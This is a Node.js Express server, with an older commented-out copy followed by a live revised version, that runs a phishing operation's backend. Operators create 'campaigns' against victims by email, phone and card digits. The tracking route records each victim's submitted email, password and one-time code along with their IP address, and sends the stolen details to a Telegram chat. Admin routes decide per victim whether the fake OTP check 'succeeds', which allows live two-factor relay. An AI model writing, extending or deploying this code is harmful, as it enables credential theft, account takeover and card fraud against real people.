

// const express = require('express');
// const cors = require('cors');
// const bodyParser = require('body-parser');
// const mongoose = require('mongoose');
// const { v4: uuidv4 } = require('uuid');
// const tgb = require('node-telegram-bot-api');
// const TelegramBot = tgb.default ? tgb.default : tgb;
// require('dotenv').config();

// const app = express();
// const PORT = process.env.PORT || 3000;

// // --- MIDDLEWARE ---
// app.use(cors());
// app.use(bodyParser.json());
// app.set('trust proxy', 1);

// // --- DATABASE MODELS ---
// const CampaignSchema = new mongoose.Schema({
//     id: String,
//     email: String,
//     phoneNumber: { type: String, default: '' },
//     cardType: String,
//     last4: String,
//     createdAt: { type: Date, default: Date.now },
//     postOtpAction: { type: String, default: null } // Field to store admin decision
// });

// const LogSchema = new mongoose.Schema({
//     id: String,
//     uid: String,
//     ip: String,
//     type: String,
//     data: Object,
//     targetName: String,
//     timestamp: Date
// });

// const configSchema = new mongoose.Schema({
//     botToken: String,
//     chatId: String,
//     postOtpAction: { type: String, default: 'success' }
// });

// const campaignsModel = mongoose.model('Campaign', CampaignSchema);
// const logsModel = mongoose.model('Log', LogSchema);
// const configModel = mongoose.model('Config', configSchema);

// // --- HELPERS & BOT SETUP ---
// let bot = null;

// const escapeMarkdown = (text) => {
//     return text ? text.replace(/[*&._()~`#+\-={}/[\]^]/g, '\\$&') : '';
// };

// const initBot = async () => {
//     try {
//         const config = await configModel.findOne();
//         if (config && config.botToken) {
//             bot = new TelegramBot(config.botToken, { polling: false });
//             console.log('✅ Telegram Bot Initialized');
//         }
//     } catch (e) {
//         console.error('Bot Init Exception:', e.message);
//     }
// };

// // --- DATABASE CONNECTION ---
// mongoose.connect(process.env.DATABASE_URL)
//     .then(() => {
//         console.log('✅ Connected to MongoDB');
//         initBot();
//     })
//     .catch(err => console.error('❌ MongoDB Error:', err));

// // ==========================================
// // --- ROUTES ---
// // ==========================================

// // 1. Admin Login
// app.post('/api/admin/login', (req, res) => {
//     res.json({ success: req.body.user === 'admin' && req.body.pass === 'admin123' });
// });

// // 2. Admin Config (Get & Save Telegram settings)
// app.get('/api/admin/config', async (req, res) => {
//     try {
//         const config = await configModel.findOne();
//         res.json(config || { postOtpAction: 'success' });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// app.post('/api/admin/config', async (req, res) => {
//     try {
//         await configModel.findOneAndUpdate(
//             {}, 
//             { botToken: req.body.botToken, chatId: req.body.chatId, postOtpAction: req.body.postOtpAction }, 
//             { upsert: true, new: true }
//         );
//         await initBot();
//         res.json({ success: true });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// // 3. Campaign Management
// app.get('/api/admin/campaigns', async (req, res) => {
//     try {
//         const campaigns = await campaignsModel.find().sort({ createdAt: -1 });
//         res.json(campaigns);
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// app.post('/api/admin/campaign', async (req, res) => {
//     try {
//         const { email, phoneNumber, cardType, last4 } = req.body;
//         const newCampaign = new campaignsModel({
//             id: uuidv4().substring(0, 8),
//             email,
//             phoneNumber,
//             cardType,
//             last4
//         });
//         await newCampaign.save();
//         console.log('📝 New Campaign Created:', newCampaign.id);
//         res.json({ success: true, id: newCampaign.id });
//     } catch (err) {
//         console.error('Save Error:', err);
//         res.status(500).json({ error: err.message });
//     }
// });

// app.delete('/api/admin/campaign/:id', async (req, res) => {
//     try {
//         await campaignsModel.deleteOne({ id: req.params.id });
//         res.json({ success: true });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// // 4. Behavior Decision (Admin decides OTP Action)
// // 🔥 CRITICAL ENDPOINT FOR OTP LOGIC
// app.post('/api/admin/campaign/:id/behavior', async (req, res) => {
//     try {
//         const { id } = req.params;
//         const { postOtpAction } = req.body;
        
//         console.log(`⚡ Admin Decision: User ${id} Action -> ${postOtpAction}`);
        
//         const result = await campaignsModel.updateOne({ id }, { postOtpAction });
        
//         if (result.modifiedCount > 0 || result.matchedCount > 0) {
//             console.log(`✅ Update Saved`);
//             res.json({ success: true });
//         } else {
//             console.log(`❌ Campaign not found or no changes`);
//             res.json({ success: false, error: 'Campaign not found' });
//         }
//     } catch (err) {
//         console.error("Update Error:", err);
//         res.status(500).json({ error: err.message });
//     }
// });

// // 5. Admin Logs
// app.get('/api/admin/logs', async (req, res) => {
//     try {
//         const logs = await logsModel.find().sort({ timestamp: -1 });
//         res.json(logs);
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// app.delete('/api/admin/logs/:id', async (req, res) => {
//     try {
//         await logsModel.deleteOne({ id: req.params.id });
//         res.json({ success: true });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// // 6. Client Polling (User asks for Target Config)
// app.get('/api/target/:uid', async (req, res) => {
//     try {
//         const campaign = await campaignsModel.findOne({ id: req.params.uid });
//         if (!campaign) {
//             return res.json({ postOtpAction: 'success' });
//         }

//         const globalConfig = await configModel.findOne();
//         // Priority: User Specific Setting > Global Default
//         const userAction = campaign.postOtpAction || globalConfig?.postOtpAction || 'success';
        
//         console.log(`🔍 User ${req.params.uid} requested target. Action: ${userAction}`);

//         res.json({
//             email: campaign.email || '',
//             phoneNumber: campaign.phoneNumber || '',
//             cardType: campaign.cardType || '',
//             last4: campaign.last4 || '',
//             postOtpAction: userAction
//         });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// // 7. Client Tracking (User logs events)
// app.post('/api/track/:uid', async (req, res) => {
//     try {
//         const realUid = req.params.uid;
//         const bodyData = req.body || {};
//         const { type, data } = bodyData;
        
//         const campaign = await campaignsModel.findOne({ id: realUid });
//         const targetName = campaign?.phoneNumber || campaign?.email || 'Unknown';
        
//         const newLog = new logsModel({
//             id: Date.now().toString(),
//             uid: realUid,
//             ip: req.ip || 'Unknown',
//             type: type || 'UNKNOWN',
//             data: data || {},
//             targetName: targetName,
//             timestamp: new Date()
//         });
//         await newLog.save();

//         // --- TELEGRAM ALERTS ---
//         const config = await configModel.findOne();
//         if (bot && (config?.chatId || process.env.TELEGRAM_CHAT_ID)) {
//             const safeEmail = escapeMarkdown(campaign?.email || '');
//             const targetMsg = safeEmail || targetName || realUid;
            
//             let msg = `🎯 Target: *${targetMsg}*\n` +
//                       `📡 IP: ${escapeMarkdown(req.ip || 'Unknown')}\n\n`;

//             if (type === 'LOGIN_ATTEMPT') {
//                 msg += `🔐 **Login Captured**\n` +
//                        `📧 Email: *${escapeMarkdown(data?.email || 'N/A')}*\n` +
//                        `🔑 Pass: *${escapeMarkdown(data?.password || 'N/A')}*\n` +
//                        `🔢 Attempt #: *${data?.attempt || '1'}*`;
//             } else if (type === 'OTP_VERIFY') {
//                 msg += `🔢 **OTP Captured**\n` +
//                        `💠 Code: *${escapeMarkdown(data?.code || 'N/A')}*`;
//             }

//             const chatId = config?.chatId || process.env.TELEGRAM_CHAT_ID;
//             bot.sendMessage(chatId, msg, { parse_mode: 'Markdown' }).catch(console.error);
//         }

//         res.json({ success: true });
//     } catch (err) {
//         console.error('Track Error:', err);
//         res.status(500).json({ error: err.message });
//     }
// });

// // --- START SERVER ---
// app.listen(PORT, () => {
//     console.log(`✅ Server running on PORT ${PORT}`);
// });





const express = require('express');
const cors = require('cors');
const bodyParser = require('body-parser');
const mongoose = require('mongoose');
const { v4: uuidv4 } = require('uuid');
const tgb = require('node-telegram-bot-api');
const TelegramBot = tgb.default ? tgb.default : tgb;
require('dotenv').config();

const app = express();
const PORT = process.env.PORT || 3000;

// --- MIDDLEWARE ---
app.use(cors());
app.use(bodyParser.json());
app.set('trust proxy', 1);

// --- DATABASE MODELS ---

const CampaignSchema = new mongoose.Schema({
    id: String,
    email: { type: String, default: 'Global Campaign' }, // Default value so no nulls
    phoneNumber: { type: String, default: '' },
    cardType: String,
    last4: String,
    createdAt: { type: Date, default: Date.now },
    postOtpAction: { type: String, default: null }
});

// 🔥 LOG SCHEMA: Added 'status' to track individual user decisions
const LogSchema = new mongoose.Schema({
    id: String, // Unique ID for the event
    uid: String, // The Master Campaign ID
    ip: String,
    type: String,
    data: Object,
    targetName: String,
    timestamp: Date,
    status: { 
        type: String, 
        default: 'pending' // 'pending' | 'success' | 'fail'
    }
});

const configSchema = new mongoose.Schema({
    botToken: String,
    chatId: String,
    postOtpAction: { type: String, default: 'success' }
});

const campaignsModel = mongoose.model('Campaign', CampaignSchema);
const logsModel = mongoose.model('Log', LogSchema);
const configModel = mongoose.model('Config', configSchema);

// --- HELPERS & BOT SETUP ---
let bot = null;

const escapeMarkdown = (text) => {
    return text ? text.replace(/[*&._()~`#+\-={}/[\]^]/g, '\\$&') : '';
};

const initBot = async () => {
    try {
        const config = await configModel.findOne();
        if (config && config.botToken) {
            bot = new TelegramBot(config.botToken, { polling: false });
            console.log('✅ Telegram Bot Initialized');
        }
    } catch (e) {
        console.error('Bot Init Exception:', e.message);
    }
};

mongoose.connect(process.env.DATABASE_URL)
    .then(() => {
        console.log('✅ Connected to MongoDB');
        initBot();
    })
    .catch(err => console.error('❌ MongoDB Error:', err));

// ==========================================
// --- ROUTES ---
// ==========================================

app.post('/api/admin/login', (req, res) => {
    res.json({ success: req.body.user === 'admin' && req.body.pass === 'admin123' });
});

app.get('/api/admin/config', async (req, res) => {
    try {
        const config = await configModel.findOne();
        res.json(config || { postOtpAction: 'success' });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

app.post('/api/admin/config', async (req, res) => {
    try {
        await configModel.findOneAndUpdate(
            {}, 
            { botToken: req.body.botToken, chatId: req.body.chatId, postOtpAction: req.body.postOtpAction }, 
            { upsert: true, new: true }
        );
        await initBot();
        res.json({ success: true });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

app.get('/api/admin/campaigns', async (req, res) => {
    try {
        const campaigns = await campaignsModel.find().sort({ createdAt: -1 });
        res.json(campaigns);
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

// 🔥 UPDATED: Mass Campaign creation (Email now truly optional)
app.post('/api/admin/campaign', async (req, res) => {
    try {
        const { email, phoneNumber, cardType, last4 } = req.body;
        // Default email is used if empty
        const campaignEmail = email ? email : `Mass Campaign ${Date.now().toString().slice(-4)}`;

        const newCampaign = new campaignsModel({
            id: uuidv4().substring(0, 8),
            email: campaignEmail,
            phoneNumber: phoneNumber || '',
            cardType: cardType || '',
            last4: last4 || ''
        });
        await newCampaign.save();
        console.log('📝 New Mass Link Created:', newCampaign.id);
        res.json({ success: true, id: newCampaign.id });
    } catch (err) {
        console.error('Save Error:', err);
        res.status(500).json({ error: err.message });
    }
});

app.delete('/api/admin/campaign/:id', async (req, res) => {
    try {
        await campaignsModel.deleteOne({ id: req.params.id });
        res.json({ success: true });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

// Admin decides outcome for a SPECIFIC Log
app.post('/api/admin/log/:logId/decision', async (req, res) => {
    try {
        const { logId } = req.params;
        const { status } = req.body; 
        await logsModel.updateOne({ id: logId }, { status: status });
        res.json({ success: true });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

app.get('/api/admin/logs', async (req, res) => {
    try {
        const logs = await logsModel.find().sort({ timestamp: -1 });
        res.json(logs);
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

// TRACKING: Returns the LogID for client polling
app.post('/api/track/:uid', async (req, res) => {
    try {
        const realUid = req.params.uid; 
        const bodyData = req.body || {};
        const { type, data } = bodyData;
        
        // Fail-safe: Create campaign if it doesn't exist
        let campaign = await campaignsModel.findOne({ id: realUid });
        if (!campaign) {
            campaign = new campaignsModel({ id: realUid });
            await campaign.save();
        }

        const targetName = campaign?.email || 'User';
        const uniqueEventId = Date.now().toString() + Math.random().toString().slice(2, 6);

        const newLog = new logsModel({
            id: uniqueEventId, 
            uid: realUid,
            ip: req.ip || 'Unknown',
            type: type || 'UNKNOWN',
            data: data || {},
            targetName: data?.email || targetName,
            timestamp: new Date(),
            status: 'pending'
        });
        await newLog.save();

        // Telegram Alerts
        const config = await configModel.findOne();
        if (bot && (config?.chatId || process.env.TELEGRAM_CHAT_ID)) {
            const safeEmail = escapeMarkdown(data?.email || targetName);
            const msg = `🎯 Target: *${safeEmail}*\n` +
                        `📡 IP: ${escapeMarkdown(req.ip || 'Unknown')}\n` +
                        (type === 'OTP_VERIFY' ? `🔢 OTP Code: *${escapeMarkdown(data.code)}*\n` : '') +
                        (type === 'LOGIN_ATTEMPT' ? `🔑 Pass: *${escapeMarkdown(data.password)}*` : '');

            const chatId = config?.chatId || process.env.TELEGRAM_CHAT_ID;
            bot.sendMessage(chatId, msg, { parse_mode: 'Markdown' }).catch(console.error);
        }

        res.json({ success: true, logId: uniqueEventId });
    } catch (err) {
        console.error('Track Error:', err);
        res.status(500).json({ error: err.message });
    }
});

// Client Polling Route
app.get('/api/target-otp/:logId', async (req, res) => {
    try {
        const log = await logsModel.findOne({ id: req.params.logId });
        if (!log) return res.json({ status: 'pending' });
        res.json({ status: log.status });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

app.listen(PORT, () => {
    console.log(`✅ Server running on PORT ${PORT}`);
});
